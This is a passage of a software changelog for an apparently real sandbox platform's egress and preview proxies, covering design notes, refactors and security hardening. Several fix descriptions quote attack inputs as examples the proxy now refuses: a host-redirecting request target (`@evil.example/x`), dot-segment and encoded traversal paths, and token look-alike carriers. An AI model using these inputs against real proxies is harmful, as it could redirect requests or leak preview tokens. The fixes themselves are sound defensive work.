- Known issue note. `.context/known-issues.md` records under the 2026-11-24 audit org binding entry that the `client.audit` facades now default the expected org from `GET /v1/auth/whoami`, and that the free functions warn until `sandfort-sdk` 0.2.0 and `@sandfort/sdk` 0.3.0.
- Public export hygiene (B95). An export of the round 109 commit failed the `scripts/export_public.sh` gates on private-path mentions in `tests/test_transport_docs_r107.py` (docstring and assertion message), an inline path join in `tests/test_uvicorn_bound_r107.py`, two pointers at private notes in `docs/credential-injection-design.md` and one in this file. The docs now name the item or cite public code instead, and four more pointers in the design doc that the gates do not match were reworded the same way. `tests/test_transport_docs_r107.py` and `tests/test_client_docs_r109.py` now skip exactly the tests that read a private file when it is absent, so the public tree runs the rest. Pointers at files that are not in the public tree were also reworded in `README.md`, `docs/egress-v2-design.md`, `docs/operations.md`, `docs/release.md`, `deploy/host-setup.sh`, `scripts/docs_theme.py` and `integrations/skills/sandfort-sandbox/SKILL.md`, and the note at the top of this file now names `context/` and `media/` as well. The leak gate of `scripts/export_public.sh` now matches any `marketing/` path and any `context/*.md` path, tolerated only in this file. New `tests/test_public_export_gates.py` exports a throwaway commit of the working tree (or the commit in `SANDFORT_EXPORT_REF`) without `--run-tests`, requires no `FAIL` line, and then runs inside the export every test file that names an excluded path, so a test that reads a private file without a `skipif` fails there too. It skips in the public tree and when `git` or the history is missing.

#### Round 108 (after tag v0.1.0-beta.91, backlog wave 2, 2026-11-29)
- B13 phase 0 (credential injection, make room). The code that runs after a CONNECT has an outcome
  moved out of `src/sandfort/egress/proxy.py` into the new `src/sandfort/egress/after_admission.py`:
  the dial (`dial`), the 200 answer and relay (`serve_admitted`), the deny and drop handling
  (`answer_denied`, `note_dropped`) and the release of the tunnel record, the slots and both sockets
  (`finish`). `proxy.py` goes from 398 to 380 lines and the new module has 131. No behaviour change.
  `tests/test_egress_proxy_room_b13.py` pins both files under 400 lines, `proxy.py` at 380 or fewer,
  and the three decision calls to the new module.
- B5 phase 1 (per-sandbox egress summary, proxy tally). New `src/sandfort/egress/summary.py` with
  `EgressTally`, which replaces the three `EgressMetrics` calls in the after-admission module one
  for one. Each decision is forwarded to the B21 counters unchanged and then counted per sandbox in
  memory. A count lands on a sandbox only after its credential verified, so a bad token whose
  username is a real sandbox id adds nothing to that sandbox. The classes `credential`, `method`,
  `cap_source` and `cap_global` are never per sandbox. The table is an LRU of 65536 sandboxes, and a
  sandbox pushed out is added to a `dropped` total with all its decisions. A client that hung up
  before a full request counts as a drop, as in B21. A failing tally is counted and logged once and
  does not touch the B21 counters or the connection. Nothing is sealed, reported or written yet:
  there is no report client, route, setting or audit row in this step (`docs/egress-v2-design.md`
  section 16.9, phases 2 to 4). `tests/test_egress_summary_b5.py` has 25 tests. The existing egress
  suite passes unchanged (938 passed, 2 skipped before phase 0, 968 passed, 2 skipped now).
- Add `egress_tls` to sandboxes (B13 phase 1a, API shape of `docs/credential-injection-design.md`
  section 4.4). Create, `PATCH` and the sandbox response carry a list of `{host, methods?,
  path_prefixes?}` rules, stored in a new column (migration 0029). A host must equal a plain
  host-name entry of the egress allowlist (422 otherwise), and `PATCH` on a sandbox created without
  `egress_tls` gets 409. The v1 policy route returns an empty rule list for such a sandbox and a new
  v2 route `POST /internal/egress/v2/policies` returns the allowlist in `rules` and the TLS rules in
  `tls`. The OpenAPI export only adds the field, and the Python SDK (`egress_tls` on both create
  calls, `set_egress_tls`), the TypeScript SDK (`egressTls`) and the MCP create tool
  (`egress_tls_hosts`, hosts only) carry it. No proxy terminates TLS yet, so a sandbox with
  `egress_tls` is accepted and stored but every current proxy refuses all of its traffic, the plain
  allowlist hosts included. The Python SDK briefing, and so the MCP `get_sandbox_briefing` tool,
  says so for such a sandbox. Not shipped: the CLI `--egress-tls-host` flag.
- **Reads of the audit log leave rows (B5 phase 5).** Until now listing, exporting and verifying the
  audit log wrote nothing, so the chain could not answer who read it. An export (`GET
  /v1/audit-events/export`) now writes one `audit.exported` row, committed before the first byte of
  the stream, so the export contains its own row when its filters admit it and the signed head names
  it as its last row. The details hold the filters given (`from`, `to`, `request_id`, `outcome`) and
  never content. A list (`GET /v1/audit-events`) or a verify (`GET /v1/audit-events/verify`) writes
  an `audit.read` row with `route` in the details, at most one per API key and route per hour. The
  calls suppressed in between are counted in the next row as `reads_coalesced` (absent when nothing
  was suppressed), using the same in-memory `RefusalCoalescer` as the capacity refusals, so a
  restart empties it and each `api` process keeps its own. A verify writes its row before the walk
  and so checks it. If the row cannot be written the call fails with 500 and an export sends
  nothing, and the coalescer slot is given back so the suppressed count is kept. A label-scoped key
  still gets 403 and its `request.denied` row, and no read row. The admin commands `audit-export`
  and `audit-verify` read the database directly and still write no row. The `/console` audit tail
  and verify are list and verify calls, so a console session adds at most one row per route per
  hour. The new module is `src/sandfort/services/audit_reads.py`, the dependency is
  `get_audit_read_rows` in `src/sandfort/api/deps.py`, and `docs/governance.md`,
  `docs/audit-for-reviewers.md` and `docs/security.md` (and the regenerated `site/docs` pages) now
  say that audit reads are recorded. Tests: `tests/test_audit_read_rows_b5.py` (19). Seven older
  test modules that seed an exact row set use the new `reads_unaudited` fixture, and
  `tests/test_console_audit.py` now asserts the read rows.
- B56 (B23 part 2): `deploy/host-setup.sh` now loads `SANDFORT-HOST-GUARD`, `SANDFORT-EGRESS-PROXY`
  and `SANDFORT-HOST-GUARD-PROXY` (and the IPv6 `SANDFORT-EGRESS-PROXY`) in the same
  `iptables-restore --noflush` ruleset as the egress chains from round 107, so one restore per
  family carries all six IPv4 chains and no live chain is flushed before its new rules are in. The
  DNS sink exception from `deploy/egress-dns-sink.sh` is part of that ruleset. Jumps are installed
  after both restores. `install_proxy_jump` now removes the old IPv6 proxy jump with `ip6tables`
  before inserting it, so a rerun no longer stacks a second jump in the IPv6 `DOCKER-USER` chain
  (found in the round 107 review). `reset_chain` is gone and `remove_jumps` takes an optional tool
  name. A restore still applies one family at a time, so a failed IPv6 restore comes after the IPv4
  chains were already swapped. Tests: `tests/test_host_setup_atomic_r108.py`.
- **Test assertions for the round 107 docs and CLI changes are now strict (B57).** The Transport
  section check in `tests/test_transport_docs_r107.py` fails on any non-blank line its parser does
  not use (a lazy continuation, an indented line before the first bullet, `-text` with no space) and
  compares the whitespace-normalised section with the full expected text.
  `tests/test_uvicorn_bound_r107.py` evaluates the environment markers of the `uvicorn` requirements
  against the project Python, pins the `docs/operations.md` paragraph that says `sandfort-server`
  raises the open-file limit and `uvicorn --factory` skips it, and checks that only `main()` calls
  `raise_open_file_limit`. `tests/test_cli_brief_r107.py` fails when `sandfort sandbox brief --json`
  prints a raw `info.id` instead of `shown(...)`. `packaging` is declared in the `dev` extra because
  a test imports it. 12 of 12 hand mutants fail the tests, tests and `pyproject.toml` only. Refs
  B57.
- **CLI: `sandfort_cli/sandboxes.py` split into modules under 400 lines, no behaviour change (B47
  step 1).** The file held `login` and the whole `sandbox` group in 1810 lines, the most changed
  product file since 2026-11-01 (74 commits). It is now a 117 line re-export hub over nine modules
  in `cli/src/sandfort_cli/`: `sandbox_common.py` (the `sandbox` group, metavars, `ref_errors`, the
  whole-number and KEY=VALUE parsers, `parse_mount`), `sandbox_view.py`, `create_helpers.py`,
  `create_cmd.py`, `sandbox_cmd.py` (list, ls, get, isolation, stop, start, reset, rm, delete),
  `login_url.py`, `login_keycheck.py`, `login_flow.py` and `login_cmd.py`. The largest is
  `login_keycheck.py` with 369 lines. Command names, options, help texts, exit codes and `--json`
  documents are unchanged. The help output of all 72 commands, hidden aliases included, is byte for
  byte the same before and after, and the `sandbox` commands keep the order create, list, ls, get,
  isolation, stop, start, reset, rm, delete, brief, resize, egress. Every name that other modules
  and tests import from `sandfort_cli.sandboxes` stays importable from there. One consequence for
  tests that patch the module: `monkeypatch.setattr(sandboxes, "open_client", ...)` no longer
  reaches the commands, because they now look `open_client` up in `create_cmd` and `sandbox_cmd`.
  The three tests that did this (`tests/test_cli_r50d.py`, `tests/test_cli_r51h.py`,
  `tests/test_cli_wait_cleanup_r60.py`) now patch those modules.
  `tests/test_cli_sandboxes_split_r108.py` pins the 400 line limit of the ten files, 44 re-exported
  names, the object identity of eight of them and the command order. The inventory of the 55 product
  files over 400 lines, with change counts and a proposed order for the next splits, is kept in the
  internal research notes. Nothing in `src/` or the API changed, so the
  OpenAPI spec is untouched.
- **docs: the commit placeholders of rounds 94 to 106 now name their commit hash (B52, round 108).**
  Every such placeholder in the round 94 to 106 sections of `CHANGELOG.md` is replaced with the
  short hash of the commit that added the bullet, found with `git log -S` on a distinctive phrase of
  each bullet. The round 96 docs bullet names only 96aa4f02, because the later commit d8748d82
  touched `.context/known-issues.md` and `CHANGELOG.md` and none of the docs it describes. A new
  test `tests/test_changelog_no_placeholder_b52.py` fails when the placeholder appears in any round
  section from 94 up to, but not including, the newest one. Rounds older than 94 are not covered and
  still hold the placeholder. (`CHANGELOG.md`, `tests/test_changelog_no_placeholder_b52.py`)
- **Descriptor reserve measured (B48).** `tests/fd_reserve_harness.py` runs the API and preview
  proxy in one process (uvicorn on loopback, SQLite, fake driver) and counts its descriptors from a
  second process, one local macOS arm64 session on 2026-11-29. A warm idle server holds about 23
  descriptors, an idle keep-alive client one, a preview stream two and a terminal websocket one (the
  Docker driver adds an exec socket, so two). With a Postgres pool (15) and the Docker client pool
  (64, `SANDFORT_DOCKER_THREAD_LIMIT`) the floor is about 100, and one org at every per-org cap adds
  up to 84. The 1024 `RESERVED_DESCRIPTORS` therefore carries about ten orgs at every cap, so the
  value stays and `tests/test_fd_reserve_r108.py` pins the arithmetic. The servers run inside the
  test process, so the test counts their own cost (idle minus what the process held before they
  started) and also passes in a full run where earlier tests left descriptors open.
  `docs/operations.md` records
  the numbers and conditions. README.md and the public AGENTS file now say that `uvicorn --factory`
  skips the open-file raise while `sandfort-server` and `python -m sandfort.main` raise it. No code
  or API change.

#### Round 107 (after tag v0.1.0-beta.91, backlog wave 1, 2026-11-29)
- **Preview proxy: one `Date` and no app `Server` on every answer, a `/` before the minted token
  query, and an idle bound for open streams and websockets (B45, B46, B33).** A proxied preview
  answer used to carry two `Date` and two `Server` headers, because uvicorn adds its own pair and
  the proxy also relayed the sandbox app's. The proxy now drops the app's `Server` and `Date` in one
  place (`response_headers` in `src/sandfort/proxy/responses.py`), so uvicorn's single pair is the
  only one and an app that sends no `Date` still gets exactly one. Dropping the app's copy was
  chosen over switching off uvicorn's `server_header` and `date_header` because it needs no change
  to the listener config, and it holds for any server in front of the proxy. The preview url that
  `POST /v1/sandboxes/{id}/preview-tokens` mints is now `<origin>/?sandfort_preview_token=...`
  instead of `<origin>?sandfort_preview_token=...`, so the path is always an explicit `/`. The CLI
  and SDK treat the url as an opaque string, so both shapes of an old url still work. New setting
  `SANDFORT_PREVIEW_IDLE_TIMEOUT_S` (default 300, `0` turns it off, 1 to 86400 otherwise, anything
  else is refused at start-up): an upstream body stream that sends no byte for that long is cut and
  frees its concurrency slot, and a websocket bridge with no data message in either direction for
  that long is closed with 1001. A message from the client alone keeps the bridge open, so does a
  message from the upstream alone. Pings and pongs do not count as traffic. The bound is time
  without traffic, not a limit on how long a connection lives. Files: `src/sandfort/proxy/idle.py`,
  `responses.py`, `app.py`, `limits.py`, `src/sandfort/config.py`,
  `src/sandfort/api/routes/sandbox_preview.py`, `docs/operations.md`, `docs/connect-guide.md`,
  `docs/preview-token-handoff-design.md`. Tests: `tests/test_proxy_idle_b33.py`,
  `tests/test_proxy_answer_headers_r107.py`, `tests/test_proxy_header_token_b27.py`. B45, B46, B33
  (2026-11-29).
- **Sandbox briefing for the agent (Siren mitigation 1).**
  `sandfort_sdk.briefing.build_briefing(info)` turns the isolation tier, the network policy
  (`block_all`, `egress_allowlist` or none recorded) and the three resource numbers of a sandbox
  record into a short text: the first sentence names the Sandfort sandbox and its tier, a tier note
  follows (`container` shares the host kernel, `gvisor` is a user-space kernel and not a hardware
  boundary, `microvm` is Kata Containers with its own guest kernel), then the resources, the network
  line, five rules and a last line that says to stop and report. The text never reads `env`,
  `labels` or the sandbox name, so it carries no `SANDFORT_` value, proxy URL or token, and
  allowlist entries are listed only when they look like a host name, a leading-dot domain or a CIDR
  range (at most 20). It is exposed as the MCP tool `get_sandbox_briefing(sandbox_id)` (17 tools
  now) and as `sandfort sandbox brief <sandbox>` (`--json` prints `{"id", "briefing"}`, errors under
  `--json` stay JSON on stdout). There is no REST route. The briefing changes only what the agent
  knows, not what the boundary allows, and the effect Anthropic measured was measured on Claude
  models, not on Sandfort. To make room for the tool, `mcp_server/sandfort_mcp.py` (396 lines) was
  split into an entry module plus `sandfort_mcp_core`, `sandfort_mcp_sandboxes`, `sandfort_mcp_run`
  and `sandfort_mcp_files` with no change to any tool name, argument or schema (tool schemas
  compared before and after, identical), and `mcp_server/pyproject.toml` lists the new modules.
  Docs: new section in `docs/isolation-tiers.md`. Files: `sdk/python/src/sandfort_sdk/briefing.py`,
  `cli/src/sandfort_cli/brief_cmd.py`, `mcp_server/`. B54, 2026-11-29.
- **`host-setup.sh` loads the egress chains in one atomic restore.** A rerun of
  `deploy/host-setup.sh` used to flush `SANDFORT-EGRESS` and append its rules one by one, so for a
  moment the live chain had neither the private-range rejects nor the connection cap. The script now
  collects `SANDFORT-EGRESS`, `SANDFORT-EGRESS-BUILD` and `SANDFORT-CONNCAP` (and the IPv6 pair)
  into one ruleset per family and loads it with `iptables-restore --noflush` (`ip6tables-restore`
  for IPv6), which swaps in the declared chains in a single transaction. The rules, the
  `SF_SANDBOX_CONN_LIMIT` default of 512 (`0` turns the cap off) and the rerun-after-reboot note are
  unchanged. A failed restore stops the script before any jump is touched, and both restore tools
  are now checked up front (not in a dry run). The host guard and egress proxy chains are still
  flushed and refilled, and `docker0` is still not covered by the cap. Files:
  `deploy/host-setup.sh`, `deploy/egress-conn-cap.sh`, `docs/operations.md`,
  `tests/test_host_setup_atomic_r107.py`. B23 part 1, 2026-11-29.
- **deps: `uvicorn` gets an upper bound of `<0.56`, and the dev server note names the entry point
  that raises the open-file limit (B53, B48 doc part, 2026-11-29).** The log redaction reads the
  arguments of uvicorn's access and websocket log lines, and uvicorn 0.55.0 changed the logged path
  on its release day (round 104b). uvicorn is pre-1.0, so a new minor can change that shape again,
  and an unpinned build would pick it up before the redaction tests ran on it. `pyproject.toml` now
  lists `uvicorn<0.56` in the runtime dependencies and in the `dev` extra. The bound covers the
  images too, because the wheel's metadata carries it next to the bare `uvicorn` in the two
  Dockerfiles. Raise it after the redaction tests pass on the next minor. `AGENTS.md` and
  `docs/operations.md` now say that `uvicorn --factory sandfort.main:create_app` does not raise the
  soft open-file limit, which only `sandfort-server` and `python -m sandfort.main` do. No behaviour
  changed. (`pyproject.toml`, `AGENTS.md`, `docs/operations.md`, `tests/test_uvicorn_bound_r107.py`,
  B53, B48, `217263dc`)
- **Edge transport policy recorded in the deployment memory and the release checklist.**
  `.context/deployment.md` has a new "Transport" section. It states the live edge policy read on
  2026-11-27: TLS 1.2 and 1.3 only, AEAD suites with ECDHE, HSTS `max-age=31536000` with
  `includeSubDomains`, the `308` redirect from http, preview `proxy-body-size` 512m, and
  certificates that are CRL-only (a CRL distribution point and no OCSP responder URI). It says these
  values come from ingress-nginx v1.13.3 defaults or live annotations and not from this repository,
  and that pinning the shared ConfigMap is an owner step (B37) with the controller migration tracked
  as B41. The probe commands are not copied, the section points to `docs/operations.md` "Edge
  transport policy". `docs/release.md` gains a "Release checklist" section with one line that runs
  that probe before each release, and `site/docs/release.html` is regenerated with
  `scripts/build_docs_site.py`. No code or behavior changes. Files: `.context/deployment.md`,
  `docs/release.md`, `site/docs/release.html`, `tests/test_transport_docs_r107.py`. B37, 2026-11-29.
- **docs: design for credential injection at the egress proxy (2026-11-29).** New
  `docs/credential-injection-design.md` describes an opt-in TLS-terminating egress mode. It is a
  design only, and no code exists for it. The design covers a per-sandbox CA derived from a new
  secret that is never stored and never enters the sandbox, and placeholder tokens that the proxy
  swaps for the real value only for an endpoint-scoped destination (host, method, path prefix). It
  also covers method and path rules, with `TRACE` and `TRACK` always refused on terminated tunnels,
  and a separate `egress_tls` field so that `egress_allowlist` stays a list of strings for existing
  clients. A v1 proxy refuses such a sandbox instead of relaying it. The trust bundle is built from
  the image's own system store, and `commit_env` stores trust variables with their path instead of
  an empty value, so TLS does not break in sandboxes created from a snapshot. Git askpass moves to
  short-lived bindings. Every sandbox credential today is handed to the code inside
  (`docs/security.md`, `context/positioning.md` §7), and this design is the plan to change that for
  HTTP(S) from allowlisted sandboxes. The design lists what breaks (pinning clients, HTTP/2,
  WebSockets, non-HTTP TLS, mutual TLS, an upstream that reflects the value). It plans delivery in
  phases 0, 1a and 1 to 5 with tests for each phase, and proposes marking the parked R1 broker
  superseded. Files: `docs/credential-injection-design.md`. B13.
- **Per-sandbox egress summary design (B5).** `docs/egress-v2-design.md` gains section 16. It
  replaces the rule that kept proxy decisions out of the audit chain with a rate-limited summary.
  The proxy counts decisions per sandbox once the credential has verified, seals its tally every F
  seconds and sends it to a new signed internal route, `POST /internal/egress/v1/reports`, with
  report keys of its own. The api applies each `(instance, seq)` once: a reporter row is created
  with `INSERT ... ON CONFLICT DO NOTHING` and read `FOR UPDATE`, and on SQLite `BEGIN IMMEDIATE`
  serialises the same steps. Counts go to the window that holds the tally end, which is the receive
  time minus `age_s`. A tally that arrives after the window's deadline is carried into a later row
  and marked. A worker writes at most one `sandbox.egress_summary` row per sandbox per window W of
  900 to 3600 s, holding counts only and no row for a window without traffic. A row carries
  `complete` false for dropped, carried or missing counts. The proxy splits a backlog into bodies of
  at most 1024 entries. After 3 refused sends it moves the counts to `dropped` and advances `seq`.
  An unknown class goes into an `unknown` count and does not cause a 422. The section also proposes
  `audit.exported` for exports and coalesced `audit.read` rows for list and verify. It lists tests
  for six phases, including concurrent applies on Postgres and reports that cross a window boundary.
  No code yet. Why: an org sees neither the outbound attempts of its sandboxes nor who read its
  audit log. (`docs/egress-v2-design.md` §16, B5, 2026-11-29)

#### Round 106 (after tag v0.1.0-beta.90, preview proxy hardening from the live check of 2026-11-28)
- **proxy: the request target can no longer change the upstream host (2026-11-28).** The proxy
  built the upstream URL by pasting the raw request target after the sandbox's `host:port`.
  uvicorn's h11 parser accepts a target that does not start with `/`, such as `@evil.example/x`,
  so on a proxy reachable without a strict edge that target could make the proxy connect to
  another host. Now a target whose `raw_path` or `path` does not start with `/`, or whose raw
  path holds `?` or `#`, answers 400 `VALIDATION_ERROR` before any upstream connection, and the
  upstream URL is built from its parts and checked to name the sandbox endpoint. On the hosted
  beta this was not reachable: the ingress-nginx edge refuses such a target, and sandbox code
  cannot reach the proxy port (checked live 2026-11-28). (`src/sandfort/proxy/paths.py`,
  `tests/test_proxy_target_r106.py`, `d1081263`)
- **proxy: sandbox apps cannot send nginx control headers to the edge (2026-11-28).** Every
  `X-Accel-*` response header from the sandbox app is dropped from every preview answer,
  public sandboxes included (`X-Accel-Redirect`, `X-Accel-Expires`, `X-Accel-Limit-Rate`,
  `X-Accel-Charset` and any other). The one exception is `X-Accel-Buffering: no` (value trimmed
  and compared without case), which is relayed so server-sent events still stream through an
  nginx edge. Websocket handshakes relay no app headers. (`src/sandfort/proxy/streaming.py`,
  `src/sandfort/proxy/app.py`, `tests/test_proxy_edge_control_r106.py`, `d1081263`)
- **proxy: cache-targeted headers are dropped on token URL answers too (2026-11-28).** The
  answer to a URL that carries the token (the one that sets the `__Host-` cookie) kept the app's
  `CDN-Cache-Control` and `Surrogate-Control`, which a CDN reads instead of `Cache-Control`. It
  now drops the same set as a private sandbox's answer, and the set is wider: every header name
  that ends in `-cache-control` other than `Cache-Control` itself (so `Akamai-Cache-Control` and
  vendor prefixes too), `Surrogate-Control` and `Edge-Control`. A query that only looks like the
  token parameter (another case, a `;` separator) gets the same token URL rule.
  (`src/sandfort/proxy/caching.py`, `tests/test_proxy_cache_targets_r106.py`,
  `tests/test_proxy_look_alike_answer_r106.py`, `d1081263`)
- **proxy: a stricter `Origin` check for the handoff and cookie requests (2026-11-28).** The
  check compared only the host. Now a request must carry exactly one `Origin`, it must be a
  serialized origin (`scheme://host[:port]`, no path, query, fragment or userinfo, no port with
  a leading zero), its scheme must be the scheme the preview is served on
  (`SANDFORT_PUBLIC_PREVIEW_URL` when set, else the request's own), and its host and port must
  equal `Host`, the default port counting as no port. `Sec-Fetch-Site` rules are unchanged. When
  a request is refused only because the preview is served on http while the browser's `Origin`
  is https on the same host and port, the proxy logs one warning per process on
  `sandfort.proxy.origins` that names `SANDFORT_PUBLIC_PREVIEW_URL`.
  (`src/sandfort/proxy/origins.py`, `tests/test_proxy_handoff_origin_r106.py`,
  `tests/test_proxy_origin_unit_r106.py`, `tests/test_proxy_origin_warning_r106.py`, `d1081263`)
- **proxy: dot segments and the reserved prefix are refused (2026-11-28).** A raw client could
  send `/__sandfort/./preview`, which httpx turns into `/__sandfort/preview` upstream, so the
  app received the handoff POST body with the token. Now a path with a `.` or `..` segment
  (percent-decoded, `;params` dropped, `/` and `\` as separators) answers 400, and so does any
  path whose first segment is `__sandfort` in any case, other than the handoff path itself.
  Browsers remove dot segments before sending, so browser previews are not affected, but a path
  segment that decodes to `.` or `..` through an encoded slash (`..%2Fconfig`) is refused too.
  (`src/sandfort/proxy/paths.py`, `src/sandfort/proxy/handoff.py`,
  `tests/test_proxy_handoff_dots_r106.py`, `d1081263`)
- **proxy: token look-alikes are removed before forwarding (2026-11-28).** Only the canonical
  carriers authenticate, unchanged. Before forwarding, and in its own log lines, the proxy now
  also strips four look-alikes. A query parameter whose decoded name equals
  `sandfort_preview_token` under ASCII case folding, with `;` read like `&`. A cookie with that
  name or the `__Host-` cookie name after trimming and ASCII case folding. A request header whose
  name, lower-cased with `_` read as `-`, is `sandfort-preview-token` or ends in
  `-sandfort-preview-token`. The parameter inside a forwarded header (for example an edge's copy
  of `$args`), also after a percent-encoded `?`, `&` or `;` and with `=` or `%3D`. Known limit: a header that holds Go-escaped JSON
  (`&`) or a doubly encoded URL (`%253F`) keeps it. (`src/sandfort/proxy/tokens.py`,
  `src/sandfort/proxy/hygiene.py`, `tests/test_proxy_token_variants_d.py`,
  `tests/test_proxy_header_query_r106.py`, `d1081263`)
- **sdk-ts: version 0.2.3 (2026-11-28).** `@sandfort/sdk` moves from 0.2.2, the version on npm,
  to 0.2.3. It carries the http base URL warning (B44, round 101) and `PreviewInfo.browserUrl`
  (round 103). (`sdk/typescript/package.json`, `sdk/typescript/src/version.ts`,
  `tests/test_ts_sdk_version.py`, `d1081263`)

#### Round 104 (after tag v0.1.0-beta.89, open-file limit of the server process)
- **server: the soft open-file limit is raised at start-up (2026-11-28).** Docker starts a
  container with a soft `RLIMIT_NOFILE` of 1024 (read on the beta VM, hard limit 524288), and a
  preview request in flight or an open preview websocket holds two descriptors. At the round
  103 caps the process would have run out of descriptors near 450 previews in flight, before
  the cap answers 503, and `EMFILE` then fails every accept and database connect in the
  process. `sandfort-server` now raises its soft limit to the hard limit (at most 1048576) for
  every role and logs the change. When the preview proxy runs in the process and the limit
  stays below twice `SANDFORT_PREVIEW_MAX_CONCURRENT` plus the upstream keep-alive pool plus a
  reserve of 1024, it logs a warning. That figure is a lower bound: web terminal websockets
  (two descriptors each, outside the preview caps) and idle client connections only have the
  reserve, which is an estimate. A platform that refuses the raise keeps its limit, and
  the start goes on. `uvicorn --factory` does not run this step. (`src/sandfort/fd_limit.py`,
  `src/sandfort/main.py`, `tests/test_fd_limit_r104.py`, `88275595`)
- **tests: log redaction checked on uvicorn 0.55.0 (2026-11-28).** uvicorn 0.55.0, released
  the same day, builds the logged path from `raw_path` and writes `"` as `%22`. The server
  installs uvicorn without a pin, so a fresh build gets 0.55.0. The token is still redacted in
  every access and websocket line. Only the test helper that builds a scope without
  `raw_path` failed, and it now passes on 0.54.0 and 0.55.0 alike.
  (`tests/test_proxy_token_hygiene_r94.py`, `40f0bbb6`)

#### Round 103 (after tag v0.1.0-beta.89, preview token handoff, shared-cache rule, preview cap defaults)
- **proxy: preview token handoff page and request header (B27, 2026-11-28).** The preview proxy
  answers the reserved path `/__sandfort/preview` on every preview host itself, and nothing on
  that path reaches the sandbox app. `GET` serves a fixed page with `Cache-Control: no-store`
  and a CSP that pins the sha256 of its one inline script. The script reads the token from the
  URL fragment, removes the fragment from history, posts the token and then opens `/`. `POST`
  requires `Origin` equal to `Host`, takes the token from a form body of at most 1024 bytes and
  answers 204 with the existing `__Host-` cookie. A bad token gets the existing 401 envelope, a
  cross-site or Origin-less `POST` gets 401 "cross-site preview request refused", other methods
  get 405 and a larger body gets 413. The proxy also reads a `Sandfort-Preview-Token` request
  header and never forwards it. When several carriers are present, only the first of header,
  query and cookie is checked, and a header token never becomes a cookie. Query tokens still
  work. (`src/sandfort/proxy/handoff.py`, `src/sandfort/proxy/answers.py`,
  `tests/test_proxy_handoff_b27.py`, `tests/test_proxy_header_token_b27.py`, `052b5d99`)
- **api, SDKs, CLI: `browser_url` next to the preview `url` (B27, 2026-11-28).** `POST
  /v1/sandboxes/{id}/preview-tokens` adds an optional `browser_url`
  (`https://<port>-<sandbox id>.<preview domain>/__sandfort/preview#sandfort_preview_token=<token>`)
  only when `SANDFORT_PUBLIC_PREVIEW_URL` is https. `url` is unchanged. The Python SDK has
  `PreviewInfo.browser_url` and the TypeScript SDK an optional `browserUrl`. `sandfort preview`
  still prints `url` in text mode, so `curl "$(sandfort preview ...)"` keeps working. The new
  `--browser` flag prints `browser_url` instead when the server sent one that carries the
  token, and `--json` includes `browser_url` only when the server sent it.
  (`sdk/python/src/sandfort_sdk/models.py`, `sdk/typescript/src/sandbox-ops.ts`,
  `cli/src/sandfort_cli/preview_browser.py`, `tests/test_preview_browser_url_r103.py`,
  `openapi/sandfort.v1.json`, `052b5d99`)
- **proxy: private preview answers are not stored by shared caches (2026-11-28).** A security
  review found that a response authenticated by the new header or by the cookie passed the
  app's `Cache-Control: public, max-age=600` through, so a caching edge in front of the preview
  domain could hand a private sandbox's response to a request without a token. For a private
  sandbox the proxy now rewrites `Cache-Control` to start with `private`, drops `public`,
  `s-maxage` and `proxy-revalidate`, keeps the other directives, and sets `private` when the app
  sent none. It merges `Cookie` and `Sandfort-Preview-Token` into `Vary` (a `Vary: *` stays) and
  drops `CDN-Cache-Control`, `<vendor>-CDN-Cache-Control` and `Surrogate-Control`. A query-token
  answer keeps `no-store`. Public sandboxes and websockets are unchanged.
  (`src/sandfort/proxy/caching.py`, `tests/test_proxy_cache_r103.py`, `052b5d99`)
- **proxy: preview cap defaults raised to 768 per sandbox and 4096 per process (B33, 2026-11-28).**
  A local load test (macOS host, a Vite-like upstream with 2000 modules, three runs per
  scenario) found that at 256 per sandbox two browsers cold loading one preview got 766 to 926
  503 `CAPACITY` answers per run and every tab broke. At 768 per sandbox and 4096 per process
  there was no 503 in 12 runs. These numbers come from one local session, not from production.
  The idle upstream keep-alive pool now follows
  `SANDFORT_PREVIEW_MAX_CONCURRENT_PER_SANDBOX` (768 when that is 0), because a pool of 20 left
  thousands of `TIME_WAIT` sockets after one cold load. `docs/operations.md` asks operators to
  keep the file descriptor limit at 16384 or more. (`src/sandfort/config.py`,
  `src/sandfort/proxy/app.py`, `tests/test_proxy_caps_r103.py`, `052b5d99`)
- **docs: the handoff is documented as implemented (2026-11-28).** `docs/preview-token-handoff-design.md`
  records the decisions as made in code. The connect guide section 4, `docs/architecture.md`,
  `docs/operations.md` and `docs/security.md` describe the header, the handoff page and the
  cache rule, and `site/docs` is rebuilt, including the spec copy and its sidecar hash.
  (`tests/test_docs_preview_handoff_r103.py`, `tests/test_site_spec_copy_r103.py`, `052b5d99`;
  the hash is recorded in the next round)

#### Round 102 (after tag v0.1.0-beta.88, architecture data model drift, preview token handoff proposal)
- **docs: the architecture data model matches the models (2026-11-28).** Every table row in
  `docs/architecture.md` now names a real `__tablename__` with its columns, the quota ledger is
  described per sandbox, and metering is described as it runs (sandbox disk, memory and vCPU
  sampled every `metering_sample_interval_s`, no snapshot or volume metering). The doctor bullet
  in `docs/operations.md` says what doctor and startup share instead of "cannot disagree". A
  test checks that every table named in the data model exists in `src/sandfort/db/models/`, and
  the reverse. (`tests/test_docs_drift_b36.py`, 7841b20e)
- **docs: preview token handoff design proposal (B27, 2026-11-28).** `docs/preview-token-handoff-design.md`
  compares a fragment handoff, a one-time code and a path token for keeping the preview token
  out of every URL a log or history keeps. It recommends the fragment handoff for browsers plus
  a request header for other clients, added next to today's query token, and lists the open
  questions. A proposal only at the time, implemented in round 103. The connect guide links it.
  (`docs/connect-guide.md`, 7841b20e)

#### Round 101 (after tag v0.1.0-beta.88, preview proxy cookie jar, failed authentication limit)
- **proxy: the upstream client keeps no cookies and adds no headers of its own (B32,
  2026-11-28).** The preview proxy shares one httpx client for every sandbox. Its cookie jar
  kept each `Set-Cookie` an app answered and sent it as `Cookie` on later requests to the same
  sandbox address that carried no cookie of their own. A browser that holds only the preview
  token cookie sends none, so one viewer's app session could reach the next viewer of the same
  preview, and a later sandbox that got the same bridge address could receive it too. The jar
  also grew without bound. The default client now uses a jar that stores nothing, and every
  upstream request drops what httpx added by itself (`Accept`, `Accept-Encoding`, `User-Agent`,
  the jar's `Cookie`), so the app sees only the headers the client sent plus the proxy's three
  `X-Forwarded-*`. The proxy also drops a client's `Forwarded`, `X-Real-IP`,
  `X-Forwarded-Port` and `X-Forwarded-Scheme`. Found while preparing the B32 contract.
  (`src/sandfort/proxy/app.py`, `tests/test_proxy_request_hygiene_b32.py`, `ee0225d0`)
- **proxy: caps on concurrent preview requests (B33, 2026-11-28).** Every proxied request and
  websocket bridge holds one slot from routing until its body is sent or the bridge closes.
  Above `SANDFORT_PREVIEW_MAX_CONCURRENT_PER_SANDBOX` (default 256) or
